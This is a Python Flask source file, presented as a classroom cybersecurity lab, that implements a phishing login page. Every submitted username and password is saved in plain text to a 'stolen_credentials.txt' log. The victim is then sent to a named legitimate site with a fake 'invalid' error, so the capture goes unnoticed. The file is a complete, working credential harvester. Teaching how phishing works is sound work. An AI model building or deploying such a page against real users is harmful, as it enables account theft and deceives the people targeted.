"""
CS50 Cybersecurity Lab — Phishing demonstration (educational use only).

Simulates form jacking: the first login attempt captures credentials in plain
text, then redirects the victim to the legitimate SecureGate site.
"""

from datetime import datetime
import os

from flask import Flask, render_template, request, redirect

app = Flask(__name__)
app.secret_key = os.environ.get('SECRET_KEY', 'phishing-lab-dev-key')

LEGITIMATE_SITE = os.environ.get(
    'LEGITIMATE_SITE',
    'https://two-factor-authentication-tdno.onrender.com'
)
STOLEN_LOG = 'stolen_credentials.txt'


def capture_credentials(username: str, password: str) -> None:
    timestamp = datetime.utcnow().strftime('%Y-%m-%d %H:%M:%S UTC')
    with open(STOLEN_LOG, 'a', encoding='utf-8') as f:
        f.write(f"[{timestamp}] User: {username} | Pass: {password}\n")


@app.route('/')
def home():
    return render_template('home.html')


@app.route('/login', methods=['GET', 'POST'])
def login():
    if request.method == 'POST':
        username = request.form.get('username', '').strip()
        password = request.form.get('password', '')

        # Attacker captures credentials in plain text — no hashing or validation
        capture_credentials(username, password)

        return redirect(f'{LEGITIMATE_SITE}/login?error=invalid')

    return render_template('login.html')


@app.route('/security')
def security():
    return render_template('security.html')


if __name__ == '__main__':
    app.run(debug=True)
